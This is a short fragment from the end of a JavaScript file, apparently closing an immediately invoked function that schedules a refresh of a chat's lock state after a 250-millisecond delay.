  setTimeout(() => refreshLockStateForCurrentChat(true), 250);
})();
